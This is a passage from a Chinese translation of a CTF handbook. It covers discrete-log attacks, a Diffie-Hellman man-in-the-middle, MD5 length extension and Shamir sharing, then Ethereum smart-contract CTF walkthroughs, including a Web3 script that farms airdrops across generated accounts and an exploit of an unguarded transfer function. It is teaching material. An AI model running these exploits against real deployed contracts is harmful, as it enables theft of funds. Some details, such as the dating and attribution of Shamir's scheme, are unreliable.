显然，这两种密码系统的安全性都建立在求解离散对数问题的困难性之上。因此，接下来我们将讨论如何计算离散对数。除非另有说明，本节涉及的代码均为 Python，并使用了 Sagemath 扩展。

### 7.5.3.2 离散对数的计算

##### 1. 暴力搜索

当 `p` 的值不太大时，可以采用暴力搜索，因为离散对数的值必然在 0 到 `p - 1` 的范围内。例如，考虑以下情况。

```
p = 31337
g = 5
y = 15676 # y = pow(g, x, p)
```

我们可以使用以下代码来查找 `x`：

```
for x in range(p):
    if (pow(g, x, p) == y):
        print(x)
        break
###### x = 5092
```

以下是一个破解椭圆曲线离散对数的暴力搜索示例。考虑以下曲线和点。

```
a = 123
b = 234
p = 31337
P = (233, 18927)
Q = (1926, 3590)
```

在 Sagemath 中定义椭圆曲线和两个点 `P` 和 `Q`，编写循环，然后就可以进行暴力破解。

```
k.<a> = GF(31337)
E = EllipticCurve(k, [123, 234])
P = E([233, 18927])
Q = E([1926, 3590])
tmp = P
for i in range(1, 31337):
    if (tmp == Q):
        print(i)
        break
    tmp += P
###### 2899
```

该方法的时间复杂度为 `O(n)`。因此，当 `P` 较小时，可以选择采用暴力搜索方法。

##### 2. 更高效的计算方法

Sagemath 内置了多种离散对数计算方法，适用于各种情况。以下代码介绍了一些常用的离散对数计算算法。

```
F = GF(31337)
g = F(5)
y = F(15676)

###### Baby step Giant Step 算法，通用，空间和时间复杂度为 O(n**1/2)。
x = bsgs(g, y, (0, 31336), operation='*')

###### 自动选择 bsgs 或 Pohlig Hellman 算法，当模数没有大素因子时效率很高。时间复杂度为 O(p**1/2)。
###### p 是模数的最大素因子
x = discrete_log(y, g, operation='*')

###### Pollard rho 算法，要求模 p 乘法群的阶为素数。时间复杂度为 O(n**1/2)。
x = discrete_log_rho(y, g, operation='*')

###### Pollard Lambda 算法在能够确定目标值范围时效率更高。
x = discrete_log_lambda(y, g, (5000, 6000), operation='+')

###### 对于椭圆曲线的情况，只需将 operation 替换为加法。
k.<a> = GF(31337)
E = EllipticCurve(k, [123, 234])
P = E([233, 18927])
Q = E([1926, 3590])

###### bsgs
n = bsgs(P, Q, (0, 31336), operation='+')

###### bsgs 或 Pohlig Hellman
x = discrete_log(Q, P, operation='+')
```

## 7.6 其他常见密码学应用

### 7.6.1 Diffie-Hellman 密钥交换

Diffie-Hellman（DH）密钥交换是一种安全协议，允许双方在没有任何预先共享知识的情况下，通过不安全的信道协商出一个对称密钥。该算法由 Bailey Whitfield Diffie 和 Martin Edward Hellman 于 1976 年提出，其密码学安全性基于求解离散对数问题的困难性。

DH 密钥交换算法流程如下：假设 Alice 和 Bob 需要秘密通信并协商一个密钥。首先，双方选择一个素数 `p` 和模 `p` 乘法群的一个生成元 `g`，这可以通过不安全信道发送。例如，选择 `p = 37` 和 `g = 2`。Alice 选择一个秘密整数 `a`，计算 `A = g^(a) mod p`，然后发送给 Bob。例如，对于 `a = 7`，`A = 2⁷ mod 37 = 17`。同样，Bob 选择一个秘密整数 `b`，计算 `B = g^(b) mod p`，然后发送给 Alice。对于 `b = 13`，`B = 2¹³ mod 37 = 15`。此时，Alice 和 Bob 可以共同推导出密钥。

`k = A^b mod p = B^a mod p = g^(ab) mod p`

在此例中，`k = 17¹³ mod 37 = 15⁷ mod 37 = 2^(13 × 7) mod 37 = 35`。

如果存在一个能够截获所有信息但无法修改信息的对手，那么由于对手只知道 `A`、`B`、`g` 和 `p`，而不知道 `a` 和 `b`，除非它能计算 `log[g]A` 或 `log[g]B`，否则无法获得协商的密钥。计算离散对数的方法和困难性前面已经描述，此处不再重复。

然而，如果一个更强大的对手还能修改信息，那么它就可以攻击 DH 密钥交换过程。

DH 中间人攻击流程如下：中间人 Eve 获取了 `p` 和 `g`，例如 `p = 37`，`g = 2`，现在 Alice 即将向 Bob 发送 `A`。此时，Eve 截获 `A`，选择一个随机数 `e[1]`，并将 `E[1] = g^(e[1]) mod p` 转发给 Bob。例如，如果选择 `e[1] = 6`，则 `E[1] = 2⁶ mod 37 = 27`。

当 Bob 向 Alice 发送 `B` 时，Eve 重复上述步骤，选择随机数 `e[2]`，并将 `B` 替换为 `E[2] = g^(e[2]) mod p` 发送给 Alice。例如，如果 `e[2] = 8`，则 `E[2] = 2⁸ mod 37 = 34`。

此时，Alice 计算密钥 `k[1] = E[2]^a mod p = g^(e[2]a) mod p = A^(e[2]) mod p`。Bob 计算密钥为 `k[2] = E[1]^b mod p = g^(e[1]a) mod p = B^(e[1]) mod p`。Eve 知道 `A`、`B`、`e[1]`、`e[2]`，自然可以计算出 `k[1]` 和 `k[2]`。当 Alice 向 Bob 发送加密消息时，Eve 截获消息，用 `k[1]` 解密得到明文，然后用 `k[2]` 加密明文并转发给 Bob，Bob 可以用 `k[2]` 正常解密消息，即他不知道密钥交换过程中发生了什么。Bob 向 Alice 发送消息时情况相同。这样，Eve 就能控制整个会话。

### 7.6.2 哈希长度扩展攻击



哈希函数是将任意比特信息映射到相同比特长度的消息摘要的方法。良好的哈希函数常用于消息认证，因为它们具有不可逆性和高度的抗碰撞性。由于哈希函数的算法是公开的，单独使用哈希函数并不安全，攻击者可以创建一个庞大的数据-哈希值数据库来执行字典攻击。为避免这种情况，通常选择 `H(salt | message)` 形式的哈希函数，其中消息前附加一个固定盐值后再进行哈希。然而，如果使用 MD（Merkle-Damgård）类型的哈希算法（例如 `MD5`、`SHA1` 等），并且密钥长度已知且消息可控，则容易受到哈希长度扩展攻击。

MD 哈希函数的特点是所有消息都通过填充一个 1 位和若干个 0 位来计算，直到二进制位长度等于 512*x*+448，最后连接一个 64 位数字以表示原始消息的长度。此外，MD 哈希函数按块计算，每个块的中间值成为下一个块的初始向量。很容易看出，如果我们知道一个中间值和当前长度，就可以附加其他消息和填充字节，然后使用中间值继续计算并获得最终的哈希值。这就是哈希长度扩展攻击的工作原理。

例如，考虑以下哈希值，假设 `hello` 是未知盐值，`world` 是可控数据。

```python
>>> msg = 'helloworld'
>>> hashlib.md5(msg).hexdigest()
'fc5e038d38a57032085441e7fe7010b0'
```

从这个哈希值中，可以得到 MD5 的四个寄存器值。

```
AA = 0x8d035efc
BB = 0x3270a538
CC = 0xe7415408
DD = 0xb01070fe
```

由于已知 MD5 算法的填充方案，我们可以计算填充后消息的值。假设附加一个新消息 `GG`，我们可以计算附加新消息后的消息，然后计算新消息的哈希值。

```python
>>> padding = '\x80' + '\x00' * (448 / 8 - 1 - len(msg)) + struct.pack('<Q', len(msg) * 8)
>>> new_msg = msg + padding + "GG"
>>> hashlib.md5(new_msg).hexdigest()
'bf566502840a5c2b9514217e9b2e5c59'
```

现在使用哈希长度扩展，从之前的哈希值计算新消息的哈希。首先，计算新消息块的填充并组装新块。

```python
>>> new_padding = '\x80' + '\x00' * (448 / 8 - 1 - len("GG")) + struct.pack('<Q', len(new_msg) * 8)
>>> new_block = "GG" + new_padding
```

使用修改后的 MD5 算法代码，通过自定义 IV 计算一个块的哈希值。可以看到，结果与正常方法获得的值相等。

```python
>>> md5(AA, BB, CC, DD, new_block)
'bf566502840a5c2b9514217e9b2e5c59'
```

由于篇幅限制，此处省略 MD5 算法的代码，鼓励读者自行完成。

使用这种攻击方法时，我们并不关心原始哈希消息的具体内容，只关心原始消息的长度，即实际应用中 `salt | message` 的长度。由于 `message` 通常是用户可控的值，只要知道服务器端盐值的长度，哈希长度扩展攻击就可能成功。由于盐值通常不会太长，可以尝试暴力破解。

目前，有一个成熟的哈希长度扩展攻击工具 `HashPump`，它是一个开源软件，可在 GitHub 上获取：[`github.com/bwall/HashPump`](https://github.com/bwall/HashPump)。

使用 `HashPump` 的示例如图 7.28 所示。输入已知的哈希值、数据、盐值（密钥）长度以及要添加的数据，输出的两行分别是新的哈希值和新数据。

![](img/506531_1_En_7_Fig28_HTML.png)

图 7.28 使用 `HashPump` 的示例

### 7.6.3 Shamir 门限方案

Shamir 门限方案（Shamir 秘密共享）是由 Shamir 和 Blackly 于 1970 年提出的一种秘密共享方案。该方案基于拉格朗日插值法，利用 k 次多项式只需 *k* 个方程即可求解所有系数的特性，开发了一种将秘密分割为 *n* 份的算法，只要知道 k 份（*k* ≤ *n*）即可恢复秘密。

假设需要 *k* 份来恢复秘密消息 *m*。选择 k-1 个随机数 *a*[1], ⋯, *a*[*k*] 和一个大素数 *p* (*p* > m*)*，构成以下模 p 多项式。

![$$ f(x)=m+{a}_1x+{a}_2{x}²+\cdots +{a}_{k-1}{x}^{k-1}\kern0.5em \operatorname{mod}\kern0.5em p $$](img/506531_1_En_7_Chapter_TeX_Equbk.png)

随机选择 *n* 个整数 *x* 并代入上述方程，得到 *n* 个数 (*x*[1],  *f*(*x*[1])), (*x*[2],  *f*(*x*[2])), ⋯, (*x*[*n*],  *f*(*x*[*n*]))，这些就是秘密消息的 *n* 份。

要恢复秘密消息，我们只需要 *k* 份，通过关联上述方程并使用拉格朗日插值法或矩阵乘法即可获得秘密消息 *m*。

目前，在 CTF 和工程中，Shamir 门限方案的常见实现是 `SecretSharing` 库，其 Python 版本实现于 [`github.com/blockstack/secret-sharing`](https://github.com/blockstack/secret-sharing)。以下是该库的基本用法。

例如，我们将明文秘密分成 5 份，持有 3 份即可恢复秘密：

```python
>>> from secretsharing import PlaintextToHexSecretSharer
>>> shares = PlaintextToHexSecretSharer.split_secret('the quick brown fox jumps over the lazy dog', 3, 5)
>>> shares
['1-5ebbc684f4163392dc727eb7e899bcd3eea45fee00228f63355b50a731b8c4b42bd005eddf597d91',
 '2-cb31cd23956e373cee0576bbf6c2a4eaaa308630780d57290b977a2830d13619c2ce9ae2e5967827',
 '3-456213dbf30c3053aa53d2ce98c5a56c5bac97ece31d01f125fae7a680707f626153a737c8bb3667',
 '4-cd4c9aae0cf01ed7115d92efcea2be590318952341518fbb848599222096a08e075f2aec88c7b887',
 '5-62f16199e31a02c72322b71f9859efb0a0747dd392ab008827378e9b1143999cb4f1260125bbfe51']
```

恢复操作如下，使用前三份进行恢复。

```python
>>> PlaintextToHexSecretSharer.recover_secret(shares[0:3])
'the quick brown fox jumps over the lazy dog'
```

## 7.7 总结

在当前的 CTF 中，大多数密码学挑战会提供 Python 或其他语言的源代码以及一些相关信息供参赛者分析；一些挑战将密码学与 Web、逆向工程甚至 PWN 技术相结合，因此通常需要一些 Web、逆向工程和 PWN 的知识。

由于密码学主要涉及数学，它要求参赛者具备良好的数学基础，例如线性代数、概率论、离散数学等课程。一旦具备了一定的数学基础，就可以进一步阅读密码学相关的书籍和论文，以进一步提升能力。在 CTF 中，大多数能够明确攻击方法的挑战实际上属于密码学类别中较不困难的一类，因此期望你能够深入探究攻击原理，而不仅仅是简单地使用现成工具。例如，当使用基于格的方法破解背包密码系统时，你需要理解构造格的原理，以便将来能够成功解决类似的挑战。

© The Author(s), under exclusive license to Springer Nature Singapore Pte Ltd. 2022
Nu1L Team
Handbook for CTFers
[`doi.org/10.1007/978-981-19-0336-6_8`](https://doi.org/10.1007/978-981-19-0336-6_8)

# 8. 智能合约

Nu1L Team^(1 )(1)
Nu1L Team, Shanghai, China



在 CTF 竞赛中，区块链是近年来出现的一种新型挑战类型。许多 CTF 竞赛都采用了区块链挑战，区块链厂商也会举办专门的区块链竞赛。然而，CTF 中出现的区块链挑战主要是智能合约挑战。本章将介绍过去出现的一些以太坊区块链挑战，分享一些个人经验，并引领你进入区块链智能合约的世界。

## 8.1 智能合约概述

### 8.1.1 智能合约简介

2008 年，中本聪发表了论文《比特币：一种点对点的电子现金系统》，标志着比特币的诞生，而比特币的底层架构概念被称为区块链。2013 年，维塔利克·布特林受比特币启发，提出了以太坊区块链，它被称为第二代区块链平台。任何学习了 Solidity 语言并拥有足够以太坊支付矿工费用的人，都可以编写智能合约并在以太坊区块链上运行。

公共访问的以太坊被划分为几个网络，包括用于金融市场交易的主网络（`mainnet`）和几个测试网络（`testnet`）。最常见的测试网络称为 Ropsten。测试网络的目的是允许用户测试自己编写的智能合约，并允许用户在测试网络上免费获取以太坊币，以便于测试智能合约。我们也可以构建自己的以太坊区块链，称为私有网络。CTF 中出现的挑战通常部署在测试网上，参与者可以零成本学习以太坊区块链，这也是智能合约挑战在 CTF 中流行的主要原因之一。

### 8.1.2 环境与工具

中国有句古话：“工欲善其事，必先利其器。”在研究以太坊智能合约之前，以下是在以太坊区块链挑战中将使用的环境和工具介绍。

1.  开发环境：Chrome、Remix、MetaMask。

以太坊智能合约的开发可以在 Chrome 中进行，因为 Solidity 语言有一个在线 IDE，`Remix`（[`remix.ethereum.org`](https://remix.ethereum.org)）。`Remix`是一个用 JavaScript 编写的 IDE，它将用户编写的 Solidity 代码编译成字节码（`opcode`），然后通过 Chrome 的`MetaMask`插件向公共以太坊区块链网络发送交易，从而实现部署智能合约和调用智能合约的效果。`MetaMask`还提供了创建个人以太坊账户的功能。如果将当前网络设置为测试网络，`MetaMask`将为用户提供获取免费以太坊的链接。

2.  以太坊区块链浏览器：Etherscan

以太坊区块链上的所有信息都可以在 Etherscan（[`ropsten.etherscan.io`](https://ropsten.etherscan.io)）上查看，该网站也存放着智能合约的源代码。因此，在许多智能合约挑战中，只需要 Etherscan 上智能合约的地址，参与者就能解决挑战。

3.  本地以太坊环境（非必需）：geth

喜欢使用命令行工具的人可以在本地终端使用`geth`程序。`geth`是一个官方可用的以太坊程序，用 Golang 语言开发，跨平台运行，并在 Github 上开源（[`github.com/ethereum/go-ethereum`](https://github.com/ethereum/go-ethereum)）。它提供了我们在使用以太坊时所需的几乎所有功能，不仅可以连接主网络和测试网络，还可以构建我们自己的私有网络并连接到他人的私有网络。如果你遇到以太坊私有网络的挑战，我们建议使用`geth`。`geth`还可以挖矿、发送交易、查询区块链信息、运行智能合约的字节码、调试智能合约等。`geth`提供了一系列 RPC（远程过程调用）接口，允许用户通过网络控制它们。然而，使用该程序存在一个问题：无论是测试网络还是主网络，同步到最新区块需要太长时间，并且消耗大量硬盘空间。对于偶尔处理区块链挑战的人来说，成本太高。一个常见的解决方案是使用`geth`程序连接到他人的 RPC，例如 infura（[`infura.io/`](https://infura.io/)）。RPC 函数列表及其使用方法可以在官方文档（[`github.com/ethereum/wiki/wiki/JSON-RPC`](https://github.com/ethereum/wiki/wiki/JSON-RPC)）中找到。尽管这些平台只包含基本功能，但对于大多数智能合约挑战来说已经足够。

4.  Python 的 Web3 包

CTF 中很少有智能合约挑战可以手动完成，大多数需要参与者编写漏洞利用脚本。编写漏洞利用脚本最方便的方法是使用 JavaScript，因为 JavaScript 有一个特殊的 Web3 库，封装了调用 RPC 函数的功能，Python 3 也有一个 Web3 包，因此喜欢使用 Python 的参与者也可以使用 Python3 编写脚本，安装命令如下。

```
pip3 install web3
```

这些工具的具体用法将在后续的挑战示例中描述。

## 8.2 以太坊智能合约题目示例

### 8.2.1 “空投”

2018 年，LCTF 中的 ggbank 是一个典型的智能合约空投挑战，下面进行解释。此挑战只提供了一个 Etherscan 链接。

*   [`ropsten.etherscan.io/address/0x7caa18d765e5b4c3bf0831137923841fe3e7258a`](https://ropsten.etherscan.io/address/0x7caa18d765e5b4c3bf0831137923841fe3e7258a)

智能合约的源代码在 Etherscan 上公开，我们可以在 Etherscan 上进行源代码审计。找到`PayForFlag`函数，可以推测这是给我们 flag 的函数。并且该函数有一个`authenticate`修饰符。

```
modifier authenticate {
    require(checkfriend(msg.sender));
    _;
}

function checkfriend(address _addr) internal pure
    returns (bool success) {
    bytes20 addr = bytes20(_addr);
    bytes20 id = hex"000000000000000000000000000000000007d7ec";
    bytes20 gg = hex"00000000000000000000000000000000000fffff";
    for (uint256 i = 0; i < 34; i++) {
        if (addr & gg == id) {
            return true;
        }
        gg <<= 4;
        id <<= 4;
    }
    return false;
}

function PayForFlag(string b64email) public payable authenticate
    returns (bool success) {
    require (balances[msg.sender] > 200000);
    emit GetFlag(b64email, "Get flag!");
}
```

在`authenticate`修饰符中，它首先使用`checkfriend`函数来判断用户的以太坊账户地址是否满足某些要求。然后`PayForFlag`函数检查用户在合约中的余额是否大于 200000。满足这两个条件后，将调用`GetFlag`函数，传入用户输入的电子邮件地址，机器人脚本会自动将 flag 发送到相应的邮箱。

我们先看看`checkfriend`函数中的逻辑，它要求发送交易的用户的以太坊账户在特定偏移处具有特定值`0x7d7ec`，只要具备以下先验知识，这很容易满足：（1）在区块链上，要发送交易，只需要拥有私钥和足够的账户余额来支付 gas（服务费）；（2）以太坊账户是公钥，可以使用私钥计算得出。



我们只需生成一个随机私钥，计算出与该私钥对应的公钥，如果计算出的公钥不满足条件，我们可以重新生成一个新的私钥。通过这种方法，我们可以获得一个特定值为`0x7d7ec`的账户地址，将其用于挑战，向合约发送交易，然后满足合约的逻辑。通过私钥计算对应公钥的示例代码如下。

```python
from ethereum.utils import privtoaddr
priv = (123).to_bytes(32, "big")
pub = privtoaddr(priv)
print("private: 0x%s\npublic: 0x%s"%(priv.hex(), pub.hex()))
```

接下来，让我们研究如何增加该合约中账户的余额。审计合约代码后，我们发现合约有一个“空投”机制，任何账户都有机会获得 1000 的免费余额。

```solidity
uint256 public constant _airdropAmount = 1000;
function getAirdrop() public authenticate returns (bool success){
    if (!initialized[msg.sender]) {
        initialized[msg.sender] = true;
        balances[msg.sender] = _airdropAmount;
        _totalSupply += _airdropAmount;
    }
    return true;
}
```

这 1000 的余额每个账户只能领取一次，不足以获取 flag。因此我们需要审计其余的函数。

```solidity
function transfer(address _to, uint _value) public
    returns (bool success){
    balances[msg.sender] = balances[msg.sender].sub(_value);
    balances[_to] = balances[_to].add(_value);
    return true;
}
```

该合约提供了将余额转移给其他用户的能力，这导致了一个问题：一个账户可以免费获得 1000，而获取 flag 需要 200000。如果 200 个账户将它们的余额都转移给一个账户，那么该账户的余额就足够获取 flag 了。账户地址是通过枚举私钥计算的，因此获得 200 个账户并不困难。

枚举账户地址的代码如下。

```python
from web3 import Web3
import sha3
from ethereum.utils import privtoaddr
my_ipc = Web3.HTTPProvider("https://ropsten.infura.io/v3/xxxxx")
runweb3 = Web3(my_ipc)
drop_index = (2).to_bytes(32,"big")
def run_account():
    salt = os.urandom(10).hex()
    x = 0
    while True:
        key = salt + str(x)
        priv = sha3.keccak_256(key.encode()).digest()
        public = privtoaddr(priv).hex()
        if "7d7ec" in public:
            tmp_v = int(public, 16)
            addr = "0x" + sha3.keccak_256(tmp_v.to_bytes(32,"big")+drop_index).hexdigest()
            result = runweb3.eth.getStorageAt(contract, addr)
            if result[-1] == 0:
                yield ("0x"+public, "0x"+priv.hex())
        x += 1
```

首先，需要在 infura 注册一个账户以获取个人的 RPC 地址，并通过 Web3 与以太坊区块链交互。在上面的账户生成函数中，它首先随机生成`salt`变量，然后在循环中使用它来生成私钥，以降低与其他参与者使用相同账户的概率。注意以下函数。

```python
runweb3.eth.getStorageAt(contract, addr)
```

该函数用于获取合约存储中指定地址的值，`contract`是合约的地址，`addr`是合约中`mapping(address => bool) initialized`变量在区块链存储中的位置，因此其目的是检测该账户号码是否已领取空投。智能合约变量在区块链存储中的位置将在后续章节中详细解释，但此处我们先跳过计算过程。

在能够随意生成账户号码之后，下一步是使用脚本向智能合约发送交易以领取空投，并将余额转移到一个特殊的账户地址。实现此过程的函数将拆分并逐一解释如下。

```python
transaction_dict = {
    'from':Web3.toChecksumAddress(main_account),
    'to':'',
    'gasPrice':10000000000,
    'gas':120000,
    'nonce': None,
    'value':3000000000000000,
    'data':""
}
addr = args[0]
priv = args[1]
myNonce = runweb3.eth.getTransactionCount(Web3.toChecksumAddress(main_account))
transaction_dict["nonce"] = myNonce
transaction_dict["to"] = Web3.toChecksumAddress(addr)
r = runweb3.eth.account.signTransaction(transaction_dict, private_key)
try:
    runweb3.eth.sendRawTransaction(r.rawTransaction.hex())
except Exception as e:
    print("error1", e)
    print(args)
    return
while True:
    result = runweb3.eth.getBalance(Web3.toChecksumAddress(addr))
    if result > 0:
        break
    else:
        time.sleep(1)
```

上面的代码片段展示了如何使用脚本发送交易。一个有效的交易应包含以下必要元素。

*   ① `transaction_dict`中发送交易所必需的几个字段。

    *   `from` – 交易的发送者，

    *   `to` – 交易的接收者，

    *   `gasPrice` – 你愿意为每单位 gas 支付的以太币数量，

    *   `gas` – 你愿意为特定交易花费的最大 gas 量，

    *   `nonce` – 发送者已发送的交易数量

    *   `value` – 转账金额

    *   `data` – 附加数据，例如创建合约的操作码或调用函数时传递的参数。

*   ② 使用发送交易的账户的私钥对交易进行签名。

*   ③ 将签名后的交易发送到区块链。

由于我们需要操作 200 个账户，因此`args`是当前迭代中我们需要操作的账户，将所有余额转移到`main_account`，而`private_key`是该账户的私钥。上述代码的目的是向当前迭代中的账户转移一定数量的以太币，因为我们需要支付发送交易的 gas 费用，而新账户默认没有以太币。为了完成这些交易，我们需要为我们的`main_account`获取一定数量的以太币，因为它在测试网络上，我们可以使用 Chrome 的 MetaMask 插件上的链接免费获取测试币。然后使用`main_account`上的以太币为每个子账户转移足够的以太币以进行后续交易。

```python
transaction_dict2 = {
    'from': None,
    'to': Web3.toChecksumAddress(constract),
    'gasPrice': 10000000000,
    'gas': 102080,
    'nonce': 0,
    "value": 0,
    'data': "0xd25f82a0"
}
transaction_dict3 = {
    'from': None,
    'to': Web3.toChecksumAddress(constract),
    'gasPrice': 10000000000,
    'gas': 52080,
    'nonce': 1,
    'value': 0,
    'data': '0xa9059cbb0000xxxxx00000000000000003e8'
}
transaction_dict2["from"] = Web3.toChecksumAddress(addr)
now_nouce = runweb3.eth.getTransactionCount(Web3.toChecksumAddress(addr))
transaction_dict2["nonce"] = now_nouce
r = runweb3.eth.account.signTransaction(transaction_dict2, priv)
try:
    runweb3.eth.sendRawTransaction(r.rawTransaction.hex())
except Exception as e:
    print("error2", e)
    print(args)
    return
transaction_dict3["nonce"] = now_nouce + 1
transaction_dict3["from"] = Web3.toChecksumAddress(addr)
r = runweb3.eth.account.signTransaction(transaction_dict3, priv)
try:
    runweb3.eth.sendRawTransaction(r.rawTransaction.hex())
except Exception as e:
    print("error3", e, args)
    return
print(args, "Done")
```

如果你已经理解了前面描述的代码片段，上面的代码就很容易理解了。首先，发送交易`transaction_dict2`，`data`的值是`0xd25f82a0`，这意味着调用智能合约的`getAirdrop`函数。`data`的前 4 个字节代表被调用的函数，即函数名的前 4 个字节的 sha3 哈希值。

```python
>>> sha3.keccak_256(b"getAirdrop()").hexdigest()
'd25f82a06034f6f7dca4981c87dda1152fc95aa0a4ec5b54012e2e0e5605d58e'
>>> sha3.keccak_256(b"transfer(address, uint256)").hexdigest()
'a9059cbb2ab09eb219583f4a59a5d0623ade346d962bcd4e46b11da047c9049b'
```



在获得免费的 1000 余额后，我们调用`transfer`函数将余额转移到主账户，数据内容为 4 字节的待调用函数 + 32 字节的主账户地址 + 32 字节的转账金额。使用不同账户重复上述过程 200 次，主账户也能收到免费空投，这样主账户余额就达到 201000，然后调用`PayForFlag`函数即可获取 flag。

### 8.2.2 使用 Remix

在上面的例子中，如果无法确定`data`字段的值怎么办？这时 Remix 就能派上用场。我们可以通过 Remix 手动调用一次函数，在日志区域获取`data`字段的值，然后将其复制到脚本中。

本节将基于 2018 年 HCTF 的 ez2win 题目讲解 Remix 的使用。该挑战提供了合约地址：`0x71feca5f0ff0123a60ef2871ba6a6e5d289942ef`，我们前往 Etherscan 获取智能合约源代码，然后按照以下步骤操作。

1.  打开 Remix，新建`ez2win.sol`文件，将源代码复制到编辑框并开始编译（图 8.1）。

2.  通过 MetaMask 注册账户后，根据挑战要求将网络切换到 Ropsten 测试网络（图 8.2）。

3.  为获取发送交易所需的以太币，点击“Buy”，在 Test Faucet 下点击“Get Ether”，将跳转到获取以太币的网站（图 8.3）。

然后返回 Remix，点击“Deploy & run transactions”标签页，在“Environment”中选择“Injected Web3”，接着在下方的“Contract”框中选择“D2GBToken”，在“At Address”字段填入挑战提供的合约地址，最后点击“At Address”（图 8.4）。这样我们就能调用合约的函数了。

![Remix 界面](img/506531_1_En_8_Fig1_HTML.png)

图 8.1

![MetaMask](img/506531_1_En_8_Fig2_HTML.png)

图 8.2

![从水龙头请求 1 个以太币](img/506531_1_En_8_Fig3_HTML.png)

图 8.3

![已部署的合约](img/506531_1_En_8_Fig4_HTML.png)

图 8.4

在本挑战的合约代码中，我们可以很容易发现目标是调用`PayForFlag`函数获取 flag；该函数的限制是我们需要在合约中拥有超过 10,000,000 的余额；`drop`函数允许每个用户获得 10 个免费余额。在本挑战中，我们仍然可以沿用前一个例子的思路，但空投金额与获取 flag 所需金额差距过大，导致该方案成本过高且需要长时间运行脚本，因此我们需要寻找其他解决方案。

Remix 中调用函数的界面如图 8.5 所示。前五个是我们可以调用的公共函数，下方是一些公共变量。在公共函数中，我们可以找到`_transfer`函数。

```solidity
function _transfer(address from, address to, uint256 value) {
    require(value <= _balances[from]);
    require(to != address(0));
    require(value <= 10000000);
    _balances[from] = _balances[from].sub(value);
    _balances[to] = _balances[to].add(value);
}
```

![Remix 中调用函数的界面](img/506531_1_En_8_Fig5_HTML.png)

图 8.5

该函数允许我们将一定数量的余额从一个账户转移到另一个账户，但单次转移不得超过 10,000,000。有了这个函数，解决方案的思路就很直观了，因为合约在初始化时会给创建合约的账户分配大量余额，所以你可以使用此函数将创建合约账户的余额转移到你自己的账户。如果有人已经解决了这个挑战且原始账户余额不足，我们可以通过查看交易记录将余额充足的账户转移到自己名下。

具体步骤如下：输入账户地址和要转移的余额数量（图 8.6），然后点击“transact”发送交易。交易确认后，可以在控制台查看交易状态。

![transact](img/506531_1_En_8_Fig6_HTML.png)

图 8.6

### 8.2.3 深入理解以太坊区块链

本节我们将通过 2018 年 HCTF 的 ethre 挑战深入探讨以太坊区块链。该挑战构建在以太坊区块链的私有网络上。

私有网络本质上与公链相同，区别在于私有网络需要相同的创世区块和链 ID 信息进行同步，且私有网络的配置是非公开的，而公有网络的信息是以太坊程序（如`geth`）中的默认配置。本挑战提供了`genesis.json`文件，用于初始化创世区块并提供链 ID 和服务器节点信息。这样你就可以本地连接到一个启用了 30303 端口的私有链。首先通过以下命令初始化创世区块：

```bash
$ geth init genesis.json
```

然后启动本地以太坊区块链应用，通过`attach`获取 CLI 界面，并添加服务器节点：

```bash
$ geth
$ geth attach
> admin.addPeer("enode://xxx")
```

接着等待本地区块链连接到远程节点，期间你可以生成新账户或导入现有账户。在本挑战中，参与者需要使用主办方提供的令牌作为以太坊账户的私钥。

```bash
##### 生成新账户
> personal.newAccount()
Passphrase: # 输入账户密码
##### 导入私钥
> personal.importRawKey("xxx")
```

本挑战的 flag 包含两部分，第一部分要求玩家账户余额大于 0。私有链没有测试网络的免费以太币领取界面，但可以像普通区块链一样进行挖矿。

```bash
##### 开始挖矿
> miner.start()
```

要获取 flag 的第二部分，我们需要找到挑战的智能合约。私有链没有可视化界面，但我们可以在控制台编写代码查找私有链中存在的所有交易。

```javascript
> for(var i=0; i<eth.blockNumber;i++) {
    var block = eth.getBlock(i);
    if(block.transactions.length != 0) {
        console.log("Block with tx: " + block.transactions.toString());
    }
}
```

然后通过交易查找该私有链上的智能合约。首先检查交易信息：

```javascript
> eth.getTransaction("Transaction Address")
```

交易的部分字段前面已简要描述，这里将深入讲解。

交易可分为三种类型：转账、创建智能合约和调用智能合约。

1.  转账

当交易的“value”不为零时，可视为转账；当“data”为空时，可视为纯转账。转账操作有八种类型：个人账户→个人账户、个人账户→智能合约、个人账户→智能合约转账并调用智能合约、个人账户→创建智能合约并转账给智能合约、智能合约→个人账户、智能合约→智能合约、智能合约→智能合约转账并调用智能合约、智能合约→创建智能合约并转账给智能合约。其中个人→个人、个人→智能合约、智能合约→个人、智能合约→智能合约是纯转账操作。

2.  创建智能合约



当交易的“to”字段为空时，这表示一个智能合约创建操作。在这类交易中，“data”字段被解释为操作码，其返回值被放置在合约的代码字段中。创建合约的交易完成后，可以通过 `eth.getCode(合约地址)` 来检索代码字段的数据。合约的地址由创建合约的账户和 `nonce` 共同决定，这确保了合约地址几乎不可能发生碰撞。计算规则如下。

```solidity
function addressFrom(address _origin, uint _nonce) public pure returns (address) {
    if(_nonce == 0x00) return address(keccak256(byte(0xd6), byte(0x94), _origin, byte(0x80)));
    if(_nonce <= 0x7f) return address(keccak256(byte(0xd6), byte(0x94), _origin, byte(_nonce)));
    if(_nonce <= 0xff) return address(keccak256(byte(0xd7), byte(0x94), _origin, byte(0x81), uint8(_nonce)));
    if(_nonce <= 0xffff) return address(keccak256(byte(0xd8), byte(0x94), _origin, byte(0x82), uint16(_nonce)));
    if(_nonce <= 0xffffff) return address(keccak256(byte(0xd9), byte(0x94), _origin, byte(0x83), uint24(_nonce)));
    return address(keccak256(byte(0xda), byte(0x94), _origin, byte(0x84), uint32(_nonce)));
}
```

###### 调用智能合约

当 `to` 的地址是合约地址且 `data` 存在时，可以视为对智能合约函数的调用。

我们如何知道一个账户是智能合约账户还是个人账户？个人账户和智能合约账户的区别如下：首先，个人账户拥有私钥并可以发送交易，而智能合约无法计算私钥，也不能发送交易；其次，个人账户的代码字段为空，因此几乎不可能存在数据（除非有人暴力破解了一个“个人账户地址==`addressFrom(账户号, Nonce)`”），而智能合约的代码段可能包含也可能不包含数据（只要智能合约代码创建时返回空值）。

我们无法确定账户中是否存在私钥，因此只能通过账户的代码段以及 `eth.getCode` 函数是否返回任何数据来判断该账户地址是否为智能合约地址。虽然智能合约的代码段可以为空，但在这种情况下，除了不能发送交易外，它与个人账户没有区别，我们可以忽略这类无意义的账户。

因此，我们可以通过审计所有交易的“to”字段（当“to”字段为空时，表示合约创建）来找到私有链上的所有合约，然后通过设置 `from` 字段来过滤出由组织者创建的所有合约。在这个挑战中，前几个区块的 `miner` 字段（打包区块的矿工账户）代表组织者的账户。

通过检查所有交易，我们只能找到一个合约地址，但实际上有三个合约。这是因为，个人账户可以创建智能合约，智能合约也可以创建智能合约。

关于操作码的详细信息，请参考官方黄皮书。

